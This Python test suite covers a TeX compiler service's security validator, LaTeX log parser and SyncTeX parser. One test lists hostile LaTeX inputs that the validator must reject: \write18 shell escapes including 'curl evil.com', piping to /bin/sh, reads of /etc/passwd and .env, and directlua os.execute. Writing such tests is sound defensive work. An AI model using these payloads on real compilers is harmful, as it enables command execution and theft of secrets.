"""Red-team security, log-parser, and SyncTeX test suite for the TeX compiler."""

from __future__ import annotations

import gzip
import unittest
from pathlib import Path

from parsers import parse_latex_log, parse_synctex_gz
from security import LatexSecurityError, validate_tex_security, verify_shared_secret


class TestCompilerSecurityAndParsers(unittest.TestCase):
    def test_texmf_cnf_hardened(self) -> None:
        cfg = (Path(__file__).parent / "texmf.cnf").read_text(encoding="utf-8")
        self.assertIn("shell_escape = f", cfg)
        self.assertIn("openin_any = p", cfg)
        self.assertIn("openout_any = p", cfg)

    def test_blocks_all_red_team_tex_payloads(self) -> None:
        payloads = [
            r"\documentclass{article}\begin{document}\immediate\write18{id}\end{document}",
            r"\documentclass{article}\begin{document}\write 18{curl evil.com}\end{document}",
            r"\documentclass{article}\begin{document}\input|/bin/sh\end{document}",
            r"\documentclass{article}\begin{document}\input{/etc/passwd}\end{document}",
            r"\documentclass{article}\begin{document}\input{../../.env}\end{document}",
            r"\documentclass{article}\begin{document}\openin1=/etc/hosts\end{document}",
            r"\documentclass{article}\begin{document}\newwrite\f\openout\f=pwn.sh\end{document}",
            r"\documentclass{article}\begin{document}\directlua{os.execute('id')}\end{document}",
            r"\documentclass{article}\usepackage{shellesc}\begin{document}hi\end{document}",
            r"\documentclass{article}\usepackage{minted}\begin{document}hi\end{document}",
            r"\documentclass{article}\begin{document}\csname write\endcsname18{id}\end{document}",
        ]
        for payload in payloads:
            with self.subTest(payload=payload[:60]):
                with self.assertRaises(LatexSecurityError) as ctx:
                    validate_tex_security(payload)
                self.assertEqual(ctx.exception.status_code, 400)

    def test_blocks_oversized_payload_dos(self) -> None:
        huge = r"\documentclass{article}\begin{document}" + ("A" * 210_000) + r"\end{document}"
        with self.assertRaises(LatexSecurityError) as ctx:
            validate_tex_security(huge)
        self.assertEqual(ctx.exception.status_code, 413)

    def test_constant_time_secret_verification(self) -> None:
        self.assertTrue(verify_shared_secret("s3cr3t", "s3cr3t"))
        self.assertFalse(verify_shared_secret("s3cr3t", "wrong"))
        self.assertFalse(verify_shared_secret("s3cr3t", None))
        self.assertTrue(verify_shared_secret("", None))

    def test_allows_clean_resume(self) -> None:
        clean = r"""
        \documentclass[letterpaper,11pt]{article}
        \begin{document}
        \textbf{Jane Doe} -- Senior Engineer (100\% ATS safe \& clean \$100k savings)
        \end{document}
        """
        validate_tex_security(clean)

    def test_parses_friendly_latex_errors(self) -> None:
        sample_log = """
This is pdfTeX, Version 3.141592653
! Undefined control sequence.
l.42 \\resumeIttem
                  {Built distributed cache}
! Missing $ inserted.
<inserted text>
                $
l.58 Led team on C_sharp migration
Overfull \\hbox (12.4pt too wide) in paragraph at lines 61--62
"""
        parsed = parse_latex_log(sample_log)
        self.assertEqual(len(parsed["errors"]), 2)
        self.assertEqual(parsed["errors"][0]["line"], 42)
        self.assertIn("Undefined command", parsed["errors"][0]["title"])
        self.assertEqual(parsed["errors"][1]["line"], 58)
        self.assertIn("Unescaped special character", parsed["errors"][1]["title"])
        self.assertEqual(len(parsed["warnings"]), 1)
        self.assertEqual(parsed["warnings"][0]["line"], 61)

    def test_parses_synctex_gzip(self) -> None:
        synctex_raw = "\n".join(
            [
                "SyncTeX Version:1",
                "Input:1:/work/resume.tex",
                "Input:2:/usr/share/texlive/article.cls",
                "{1",
                "h1,25:4718592,7864320:13107200,786432,0",
                "h2,99:4718592,9864320:13107200,786432,0",
                "x1,41:4718592,15728640",
                "}1",
            ]
        ).encode("utf-8")
        gz = gzip.compress(synctex_raw)
        records = parse_synctex_gz(gz, "resume.tex")
        self.assertEqual(len(records), 2)
        self.assertEqual(records[0]["line"], 25)
        self.assertEqual(records[0]["page"], 1)
        self.assertAlmostEqual(records[0]["x"], 72.0, places=1)
        self.assertAlmostEqual(records[0]["y"], 120.0, places=1)
        self.assertEqual(records[1]["line"], 41)


if __name__ == "__main__":
    unittest.main()
